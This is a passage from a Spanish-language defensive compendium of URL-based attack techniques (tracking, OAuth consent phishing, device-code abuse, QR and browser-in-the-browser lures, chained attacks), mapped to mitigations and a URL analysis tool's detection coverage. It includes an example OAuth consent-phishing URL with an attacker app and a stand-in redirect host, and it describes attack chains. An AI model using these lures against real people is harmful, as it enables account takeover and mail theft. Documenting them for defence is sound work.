| 4.2 y 4.6, **en el destino** | **Sí, por el otro lado** | **Security Analysis** y **HTTP Headers** no buscan la carga: evalúan si el destino está preparado para resistirla. `headers.csp.*` (XSS), `headers.framing.*`, `headers.nosniff.*`, `headers.cookie.*`, `headers.referrer.*`, `headers.hsts.*`. Es mitigación del sitio, no de la URL |

---

## Técnica 5 — La URL contra la privacidad

El seguimiento en enlaces tiene su propio compendio, más detallado:
[`compendio-seguimiento-enlaces.md`](compendio-seguimiento-enlaces.md).

### Variantes y ejemplos

**5.1 Parámetros de rastreo de campaña y de clic.**

```text
?utm_source=boletin&utm_medium=email&utm_campaign=…
?fbclid=IwAR…    ?gclid=…    ?msclkid=…    ?igshid=…    ?mc_eid=…
```

**5.2 Identificador por destinatario.** El parámetro no mide una campaña: te nombra.

```text
?u=8f14e45fceea167a5a36dedd4bea2543     hash de tu dirección de correo
/r/8f14e45f                             el identificador en la ruta, no en la consulta
```

**5.3 Datos sensibles en la propia URL.**

```text
https://example.com/restablecer?token=eyJhbGciOi…
https://example.com/factura?dni=…&correo=…
https://example.com/invitacion#clave=…
```

**5.4 Rebote para esquivar las defensas del navegador (*bounce tracking*).** Una redirección
intermedia por el dominio del rastreador, para que fije una cookie de *primera* parte antes de
devolverte.

### Descripción e impacto

En 5.1 el daño es agregado y conocido. En 5.2 es individual: abrir el enlace confirma quién eres, que
la dirección es real, cuándo lo leíste y desde qué IP, y un hash de correo es reversible en la
práctica porque el espacio de direcciones es enumerable. En 5.3 el problema es que **una URL se
escribe en muchos sitios**: el historial, el `Referer` que se envía al siguiente servidor, los logs
del servidor y los del proxy corporativo, la caché de la CDN y el chat donde se pegó. Un token de
sesión en la consulta es un token publicado.

### Mitigación en el ecosistema

- **Brave** elimina los parámetros de rastreo conocidos de la URL antes de pedirla, y **Firefox** lo
  hace en modo estricto de la protección contra el rastreo. **Safari** quita los identificadores de
  clic en navegación privada y en los enlaces que se abren desde Mail y Mensajes.
- **Brave** ataca además 5.4 con *debouncing* y *unlinkable bouncing*; **Safari** limita la vida de la
  cookie fijada tras un rebote con navegación entre sitios.
- **Extensiones** como uBlock Origin y ClearURLs cubren 5.1 y parte de 5.2.
- **`Referrer-Policy`** por defecto en los navegadores modernos (`strict-origin-when-cross-origin`)
  recorta la fuga de 5.3, pero solo entre sitios y solo de la ruta: el origen se sigue enviando, y la
  URL completa sigue quedando en historial y logs.
- **Nadie mitiga 5.2 cuando el identificador va en la ruta**: no hay lista de nombres que valga,
  porque no hay nombre.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 5.1 Parámetros de rastreo | **Sí, es la herramienta central** | **Smart Cleaner**, con `packages/rules/data/tracking-params.json` (37 reglas, catálogo 1.6.0) y dos modos: `safe` quita lo que no cambia el contenido, `max` es más agresivo. Cada parámetro quitado se justifica con su motivo (`clean.reason.campaign`, `.ad-click`, `.email`, `.analytics`, `.social`, `.affiliate`). **Explain URL** los marca sin quitarlos (`explain.part.param.tracking`) y **Smart Check** los cuenta en su apartado de seguimiento |
| 5.2 Identificador por destinatario | **Parcial** | En la consulta, cuando el nombre está en el catálogo, con el motivo correcto (`clean.reason.email`: «identifica el correo y a la persona que lo abrió»). **En la ruta, no**, y no se puede resolver con una lista de nombres |
| 5.3 Datos sensibles en la URL | **Sí, como información** (012, etapa C, publicada) | **Explain URL**: `secret-jwt`, `secret-token` y `secret-email` (`info`) dicen que la consulta, el fragmento o la ruta parecen llevar un token o un correo, explican dónde queda escrita una URL y no reproducen el valor; no se guardan ni se registran. Hasta dónde llega: `secret-token` decide por longitud y entropía, con un umbral decidido el 2026-12-14 sobre falsos positivos medidos (`specs/012-url-signals/validation/false-positives.md`). Además, **URL Parser** y **Explain URL** ponen cada parámetro y el fragmento a la vista. Y **Security Analysis** cubre el canal de fuga por el otro extremo: `headers.referrer.missing` y `headers.referrer.unsafe-url` dicen que el destino filtra la URL completa al siguiente sitio. Candidata A10. Es también la razón por la que esta plataforma no registra nunca URLs ni IPs, y por la que su enlace de acceso a la cuenta es de un solo uso |
| 5.4 Rebote | **Parcial** | **Redirect Inspector** muestra la cadena completa, así que el rebote se ve. Que esa forma concreta sea rastreo no se nombra |

---

## Técnica 6 — Abusar de la confianza en una plataforma legítima

### Variantes y ejemplos

**6.1 Phishing de consentimiento OAuth.**

```text
https://login.microsoftonline.com/common/oauth2/v2.0/authorize
    ?client_id=<aplicación del atacante>
    &redirect_uri=https://example.net/recoger
    &scope=Mail.Read offline_access Files.Read.All
    &response_type=code
```

**6.2 Flujo de código de dispositivo.** El atacante inicia un *device code flow*, obtiene el código y
convence a la víctima de teclearlo en la página legítima (`microsoft.com/devicelogin`).

**6.3 Documento compartido como señuelo.**

```text
https://ejemplo.sharepoint.com/:b:/g/personal/…/Factura.pdf
https://docs.google.com/document/d/…/edit
https://ejemplo.notion.site/…
```

### Descripción e impacto

La URL es correcta hasta el último carácter. El host es el proveedor de identidad **de verdad**, el
certificado es válido, la reputación del dominio es inmejorable y la página de inicio de sesión es la
auténtica: **la contraseña no se roba y el segundo factor no se elude, se respeta**. Lo que la
víctima concede, pulsando «Aceptar», es lectura permanente de su correo y sus ficheros a una
aplicación de un tercero, con un token de refresco que sobrevive al cambio de contraseña y al MFA.
En 6.2, la víctima se autentica correctamente en el sitio correcto y la sesión se la queda quien
inició el flujo; no hay ni una URL maliciosa en todo el proceso.

Es la técnica con **peor relación entre impacto y detectabilidad** de todo el compendio: alta la
primera, nula la segunda por análisis de forma. La señal, cuando existe, es semántica: qué
`client_id` es, qué `scope` pide y a dónde apunta el `redirect_uri`.

### Mitigación en el ecosistema

- **Microsoft Entra ID** permite restringir el consentimiento de usuario (solo aplicaciones de
  editor verificado, solo permisos de bajo impacto, o nada sin aprobación de un administrador), y
  bloquear el flujo de código de dispositivo con acceso condicional. **Google Workspace** tiene el
  control equivalente con la lista de aplicaciones de terceros de confianza.
- Esas dos son, con diferencia, las mitigaciones más eficaces de esta técnica, y son **de
  administración, no de producto**: ninguna herramienta de URL las sustituye.
- **La revisión periódica de aplicaciones autorizadas** por la persona es la única defensa a
  posteriori, y nada la recuerda.
- **Nada mitiga 6.3**: el documento está donde dice y dentro hay un botón. La cadena de confianza se
  rompe un salto más adentro de donde llega cualquier análisis de URL.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 6.1 Consentimiento OAuth | **No** | Hasta dónde llega: **Explain URL** y **URL Parser** nombran y decodifican cada parámetro, con lo que `scope`, `client_id` y `redirect_uri` quedan legibles y la persona puede ver qué permisos se piden y a dónde vuelve el código. Es lo máximo que puede hacerse sin juzgar la aplicación. `nested-url` salta por el `redirect_uri` |
| 6.2 Código de dispositivo | **No, y no hay URL que analizar** | La URL implicada es la legítima del proveedor. Queda fuera por completo |
| 6.3 Documento señuelo | **No, y es el límite honesto del producto** | Ninguna señal de forma puede distinguir estas URLs de las buenas, porque no se diferencian en la forma. Hasta dónde llega: lo accionable no es una regla, es **no afirmar lo que no se sabe**. `security.not-checked.content` lo declara, `reputation.not-listed` dice expresamente que no aparecer en las listas no garantiza nada, y una prueba de los catálogos impide que ningún texto de Smart Check diga «seguro» o «fiable» |

---

## Técnica 7 — Ataques en los que la URL no se ve

### Variantes y ejemplos

**7.1 Quishing (QR).** La URL va dentro del código. Nadie la lee antes de abrirla, y se abre en el
móvil, donde la barra de direcciones trunca.

**7.2 Browser-in-the-browser (BitB).** Una ventana de navegador dibujada con HTML y CSS *dentro* de
la página, con su barra de direcciones falsa mostrando el dominio correcto y hasta el candado.

**7.3 Enlace solo en la capa visual.** Dentro de un PDF, de una imagen con `<map>`, de un SVG.

**7.4 Punycode en el remitente** del correo, no en el enlace.

### Descripción e impacto

Son el origen de casi todas las demás: explican de dónde sale la URL que la persona acaba teniendo
delante. El impacto propio es que **eliminan la oportunidad de inspección**: no hay cadena que leer,
copiar ni pegar. En 7.2, además, la comprobación en la que todo el mundo confía —mirar la barra de
direcciones— es precisamente la que está falsificada.

### Mitigación en el ecosistema

- **iOS y Android muestran la URL** antes de abrirla al escanear un QR con la cámara, lo que convierte
  7.1 en una variante de la técnica 1 siempre que la persona la lea. Que la lea es otra cosa.
- **Contra 7.2 no hay mitigación técnica**; la comprobación que lo desmonta es intentar arrastrar la
  ventana fuera del navegador, o maximizarla. De nuevo, el **gestor de contraseñas** lo detecta sin
  esfuerzo: el formulario está en el dominio del atacante y no se ofrece ninguna credencial.
- **Los clientes de correo** muestran el dominio real del remitente y marcan los externos, lo que
  cubre parte de 7.4.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 7.1 – 7.4 | **No, y es correcto que no** | Quedan fuera por definición: el producto recibe una URL ya escrita. Hasta dónde llega: son la razón de ser del diseño de **Smart Check**, cuya fase 1 funciona **sin red y en el navegador** precisamente porque el enlace llega de un mensaje y lo que la persona necesita es una respuesta inmediata en lenguaje llano antes de pulsar. La mitigación que ofrece el producto es *existir en el momento de la duda*, no detectar el QR |

---

## Técnica 8 — Cadenas combinadas

### Variantes y ejemplos

Los ataques reales no son una entrada de este compendio: son tres o cuatro encadenadas.

**8.1 La cadena limpia.**
QR (7.1) → acortador (2.1) → redirección abierta en un dominio universitario (2.3) → formulario
alojado en `pages.dev` (1.8) → consentimiento OAuth (6.1).
En ningún salto hay un carácter raro, ni un dominio con mala reputación, ni un certificado inválido.

**8.2 La cadena sucia.**
Marca en el subdominio (1.4) + TLD `.zip` (1.7) + separador U+2215 (3.4) + `@` (1.5) + cloaking por
rango ASN (2.6).
Las cuatro primeras se ven sin tocar la red; la quinta hace que lo que descargue el analizador no sea
lo que descargue la víctima.

**8.3 La cadena con tiempo.**
Enlace limpio en el envío → pasa el filtro del correo → el destino del acortador se cambia a las dos
horas (2.1) → la víctima pulsa al día siguiente.
El análisis fue correcto y el resultado, inútil: se analizó otra URL.

### Descripción e impacto

El impacto de combinar no es sumar: es **anular la defensa que mira una sola cosa**. Cada eslabón
está elegido para quedar por debajo del umbral de alguien: el acortador por debajo del filtro de
reputación, la plataforma compartida por debajo del de dominios, el cloaking por debajo del de
contenido. La conclusión para el diseño de producto es que el valor está en **contar señales
independientes y débiles**, no en encontrar la señal definitiva: no existe. Y en 8.3, que **un
análisis tiene fecha**: decir cuándo se hizo es parte de decir qué significa.

### Mitigación en el ecosistema

- **Safe Links y equivalentes** atacan 8.3 por el único sitio por donde se puede: analizar en el
  momento del clic, no en el del envío.
- **Lo demás es defensa en profundidad**: reputación en el resolutor DNS, Safe Browsing en el
  navegador, restricción de consentimiento en el directorio, gestor de contraseñas en la persona.
  Ninguna capa por separado para 8.1.

### Cobertura en URL Pocket Knife

| Aspecto | Cobertura | Herramienta y señal |
|---|---|---|
| Acumular señales independientes | **Sí, es el diseño de Smart Check** | `packages/rules/data/check/levels.json` lleva cada condición con su efecto, su apartado y la herramienta que la produce, y el nivel sale de la combinación, no de una regla suelta. Los apartados son cinco: sitio real, disfraz, destino oculto, seguimiento y destino |
| Ser honesto cuando falta información | **Sí** | Es la diferencia entre «sin señales de alarma» y «no pudimos comprobarlo todo». Una lista no consultada o una cadena que no llega dan **«incompleto»**, nunca «sin señales» (`check.reason.reputation-not-consulted`, `.chain-timeout`, `.chain-network`, `.chain-unresolvable`) |
| Reproducibilidad en el tiempo (8.3) | **Sí** | Toda respuesta que dependa del catálogo declara su `catalogVersion` (Principio X), y `reputation.stale` avisa cuando los datos de una lista llevan más de un día sin actualizarse. Lo que **no** hay es reanálisis: una entrada del historial o de un informe es lo que se midió aquel día, y así debe leerse |
| El eslabón que sigue (8.1, 8.2) | **No** | Hasta dónde llega: ninguna herramienta puntúa una cadena como un todo más allá de los niveles de Smart Check, y el cloaking de 2.6 no es alcanzable. Es el techo del producto, y los textos no lo esconden |

---

## 9. Recomendaciones para la persona

En orden de utilidad, no de dificultad.

1. **Desconfía de la fuente antes que de la cadena.** Un mensaje que no esperabas y que mete prisa es
   la señal más fiable de todas, y es independiente de la URL. Ninguna de las ocho técnicas funciona
   si no abres el enlace.
2. **Usa un gestor de contraseñas y deja que él rellene.** Si no te ofrece la credencial, el dominio
   no es el que la guardó. Es la única defensa que cubre a la vez los homógrafos, el typosquatting,
   la marca en el subdominio, el `@`, el BitB y el phishing alojado en una plataforma legítima, y no
   depende de ninguna lista ni de tu vista.
3. **Lee el host de derecha a izquierda.** Busca la primera `/` después de `//`, y de ahí hacia la
   izquierda hasta el penúltimo punto: eso es el dominio registrable, y es lo único que cuenta. Todo
   lo que hay antes lo pone quien registró el dominio.
4. **Si hay una `@` antes de la primera `/`, el sitio es lo que va después.** Sin excepciones.
5. **Mira el esquema.** `javascript:`, `data:`, `file:` o un esquema que abre una aplicación no son
   páginas web. Un enlace que no empieza por `https://` merece una pausa.
6. **Sospecha de cualquier `%` en el nombre del sitio**, y de un `%25` en cualquier parte: nadie
   codifica un host por una razón honesta.
7. **No juzgues un acortador: ábrelo en una herramienta, no en el navegador.** No dice a dónde lleva,
   y eso es todo lo que se sabe de él.
8. **El candado solo dice que la conexión va cifrada.** Nunca ha dicho quién está al otro lado, y
   cualquiera obtiene un certificado válido gratis en cinco minutos.
9. **Antes de escribir una contraseña, vuelve a mirar la barra de direcciones**, y si la ventana
   parece un navegador dentro de la página, intenta arrastrarla fuera.
10. **Si lo que te piden es «Aceptar» en una pantalla de permisos**, lee qué aplicación los pide y
    qué pide: ahí la URL es auténtica y el problema está en el texto, no en el enlace.
11. **Revisa cada cierto tiempo las aplicaciones autorizadas** en tus cuentas de correo y de trabajo.
    Es la única forma de deshacer un consentimiento que ya diste.
12. **Quita el rastreo antes de reenviar un enlace.** No es solo tu privacidad: un identificador por
    destinatario señala a quien te lo envió.
13. **No pegues en un chat una URL con un token dentro.** Queda escrita en el historial, en los logs
    y en la vista previa.
14. **«Sin señales de alarma» no es «seguro».** Ninguna herramienta, esta incluida, puede ver el
    contenido que te servirá el sitio a ti, en tu dispositivo, en ese momento.

---

## Anexo A. Candidatas a señal nueva

Lo que hoy no se detecta y podría detectarse, por lo que aporta frente a lo que cuesta. Cada regla
nueva añade al menos un caso al corpus (Principio VI y Principio X).

**Nueve de estas candidatas salieron en**
[`specs/012-url-signals/`](../specs/012-url-signals/), repartidas en tres etapas por lo que
necesita cada una (A: sin datos nuevos; B: listas cortas en el catálogo; C: criterio de
interpretación). Las tres etapas están publicadas desde el 2026-12-15, y la tabla de abajo dice en
qué etapa cae cada una. Con A13, que ya estaba hecha, y A1 y A6, descartadas, **no queda ninguna
candidata abierta**.

**A4 no existe.** El número quedó sin asignar al redactar el compendio (2026-12-12): no aparece en
ninguna versión de esta tabla. No se reutiliza, para que A1–A13 sigan nombrando lo mismo en la 012 y
en el historial, como con las tareas.

**A1 está descartada**, y no por coste: **011 FR-011** decidió el 2026-12-11 que un subdominio que
contiene el nombre de otro sitio no es una señal propia, porque lo cubre destacar el dominio
registrable real. La 012 no lo reabre. **A6 (combosquatting) también queda fuera** de la 012, por el
mismo criterio y por un motivo propio: exigiría una lista de marcas y otra de palabras de trámite, y
acusaría a un dominio bien escrito que puede ser legítimo (`apple-store-madrid.com` puede ser una
tienda real).

| # | Señal candidata | Técnica | Dónde iría | Coste | Estado |
|---|---|---|---|---|---|
| A1 | Dominio conocido del catálogo dentro del subdominio, con otro dominio registrable | 1.4 | — | — | **Descartada** (011 FR-011) |
| A2 | Caracteres invisibles en el host (ZWSP, soft hyphen, RLO) | 3.5 | `core`, sin datos nuevos | muy bajo | **Hecha** (012, etapa A — FR-010, FR-011), publicada el 2026-12-15 |
| A3 | Separadores Unicode engañosos (`∕`, `。`, `．`), distinguiendo los que IDNA normaliza | 3.4 | `core`, lista corta de puntos de código | bajo | **Hecha** (012, etapa B — FR-020, FR-021), publicada el 2026-12-15 |
| A5 | Barra invertida: subir el aviso de URL Parser a señal de Explain URL | 3.3 | `core`, ya detectado | muy bajo | **Hecha** (012, etapa A — FR-012), publicada el 2026-12-15 |
| A6 | Combosquatting: marca del catálogo más palabra de trámite | 1.3 | — | — | **Fuera de la 012** (Clarifications 2026-12-11) |
| A7 | Destino de redirección codificado en base64 o relativo (`//host`) | 2.3 | `core`, amplía `nested-url` | medio | **Hecha** (012, etapa C — FR-031), publicada el 2026-12-15 |
| A8 | Esquemas de aplicación y enlaces profundos | 3.8 | lista en `rules`, junto a los peligrosos | medio | **Hecha** (012, etapa B — FR-022, FR-023), publicada el 2026-12-15 |
| A9 | Formas de carga en la consulta (recorrido de rutas, CRLF, HPP, destino SSRF) | 4 | `core`, informativo, nunca veredicto | medio | **Hecha** (012, etapa C — FR-032), publicada el 2026-12-15 |
| A10 | Token o dato personal aparente en la URL | 5.3 | `core`, por forma y entropía | medio-alto | **Hecha** (012, etapa C — FR-033, FR-034), publicada el 2026-12-15 |
| A11 | Plataforma compartida como señal propia, no solo como atenuante | 1.8 | reutiliza `shared-platforms.json`, con los sitios donde publican terceros | bajo | **Hecha** (012, etapa B — FR-024, FR-025), publicada el 2026-12-15 |
| A12 | URL anidada en el fragmento | 2.8 | `core`, amplía `nested-url` | bajo | **Hecha** (012, etapa A — FR-013), publicada el 2026-12-15 |
| A13 | `meta refresh` o redirección por script al final de la cadena | 2.7 | — | — | **Ya hecho** desde la 001 (012 research R8) |

A2, A5 y A12 no necesitan ningún dato nuevo: son la etapa A de la 012. **Ninguna de las nueve toca
la red**: A13, que era la única, resultó estar hecha desde la 001.

---

## Anexo B. Lo que este compendio no cambia

- **Sin veredicto fuera de Smart Check.** Security Analysis y URL Reputation siguen sin nivel
  (002 FR-064, 010 FR-004). Smart Check es la excepción, y acotada (011 FR-063).
- **Ningún nivel significa «seguro».** Las técnicas 2.6, 6.1 y 6.3 son la demostración de por qué.
- **Una lista no consultada no es «no listado».** Da «incompleto».
- **El núcleo no tiene textos.** Cada señal nueva devuelve `{ code, params }`, y su texto vive en
  `packages/i18n`.
- **Los códigos de mensaje son contrato público.** Una señal nueva es MINOR en el catálogo; cambiar
  el significado de una existente es MAJOR.

---

## Anexo C. Normas que respaldan cada técnica

Las normas describen cómo **debe** comportarse el protocolo; las técnicas de este compendio explotan
la distancia entre eso, lo que hace cada programa y lo que lee la persona. Por eso una técnica no
tiene «su» RFC: tiene las normas que explican por qué funciona y cuál es la conducta correcta. Donde
no hay norma, se dice. Los RFC son de la IETF; «WHATWG» son los estándares vivos que siguen los
navegadores, y que el proyecto adopta como referencia (Principio II).

| Técnica | Normas | Qué aportan aquí |
|---|---|---|
| 1. Suplantar el nombre del sitio | WHATWG URL Standard (análisis del host); **UTS #46** (procesamiento IDNA de Unicode); **RFC 5890–5893** (IDNA2008); **UTS #39** (mecanismos de seguridad de Unicode: confundibles y mezcla de sistemas de escritura); **RFC 3986** §3.2.1 (información de usuario) y §7.5 (información sensible); RFC 6761 (nombres de uso especial); Public Suffix List (no es una norma, pero define el dominio registrable) | Por qué `аpple.com` es otro dominio y cómo se detecta (1.1); por qué lo que va antes de `@` no es el sitio (1.5); por qué `3221225994` es una IPv4 en el analizador de WHATWG (1.6). El typosquatting y el combosquatting no tienen norma |
| 2. Ocultar a dónde lleva | **RFC 9110** §15.4 (redirecciones `3xx`) y §10.2.2 (`Location`); **WHATWG Fetch** (cómo sigue redirecciones un navegador); **WHATWG HTML** (`meta refresh` y navegación); RFC 3986 §3.5 (el fragmento no se envía al servidor) | La semántica de cada salto (2.1–2.3), la redirección en el cliente (2.7) y el destino en el fragmento (2.8). El cloaking (2.6) no tiene norma: es conducta del servidor |
| 3. Confundir al que lee la URL | **WHATWG URL Standard** (barra invertida, eliminación de tabuladores y saltos, esquemas especiales); **RFC 3986** §2.1 y §2.4 (codificación percent; no decodificar dos veces) y §5.2.4 (eliminar `.` y `..`); RFC 3629 (UTF-8: las formas sobrelargas son inválidas); **UAX #9** (algoritmo bidireccional: RLO); UTS #46 (separadores que se normalizan); RFC 7595 (registro de esquemas); RFC 6068, RFC 3966 y RFC 5870 (`mailto`, `tel`, `geo`); RFC 6335 y el registro de puertos de IANA | La diferencia entre RFC 3986 y WHATWG **es** el *parser differential* de esta técnica; las demás explican cada variante |
| 4. La URL como vehículo de carga | **RFC 9112** (sintaxis de HTTP/1.1: CRLF y destino de la petición); RFC 9110; **RFC 9111** (caché: engaño y envenenamiento, 4.6); RFC 3986 §5.2.4 (recorrido de rutas); para SSRF, **RFC 6890** (registro de direcciones de propósito especial), RFC 1918, RFC 3927 (enlace local, `169.254.0.0/16`), RFC 4291 (IPv4 mapeada en IPv6), RFC 6598 y RFC 5737 | Qué direcciones bloquea la protección SSRF del Principio V y por qué. Las inyecciones (SQL, plantillas, comandos) no tienen RFC: son fallos de aplicación |
| 5. La URL contra la privacidad | **RFC 6973** (consideraciones de privacidad en protocolos); RFC 9110 §10.1.3 (`Referer`); W3C Referrer Policy; RFC 3986 §7.5 | Por qué una URL con un token es un token publicado (5.3). El rastreo por parámetros se desarrolla en [`compendio-seguimiento-enlaces.md`](compendio-seguimiento-enlaces.md), anexo C |
| 6. Abusar de la confianza en una plataforma | **RFC 6749** (OAuth 2.0), en especial §10.15 (redirectores abiertos); **RFC 8628** (concesión por código de dispositivo, 6.2); **RFC 9700** (buenas prácticas de seguridad de OAuth 2.0: comparación exacta de `redirect_uri`); RFC 7636 (PKCE) | El 6.1 y el 6.2 son flujos conformes con la norma usados contra la persona; RFC 9700 dice qué deben exigir los proveedores |
| 7. La URL no se ve | ISO/IEC 18004 (códigos QR; no es de la IETF); RFC 6531 y RFC 6532 (correo internacionalizado, 7.4); RFC 7489 (DMARC) | Solo describen el soporte. El browser-in-the-browser no tiene norma |
| 8. Cadenas combinadas | — | No hay norma; cada eslabón remite a la técnica que lo describe |
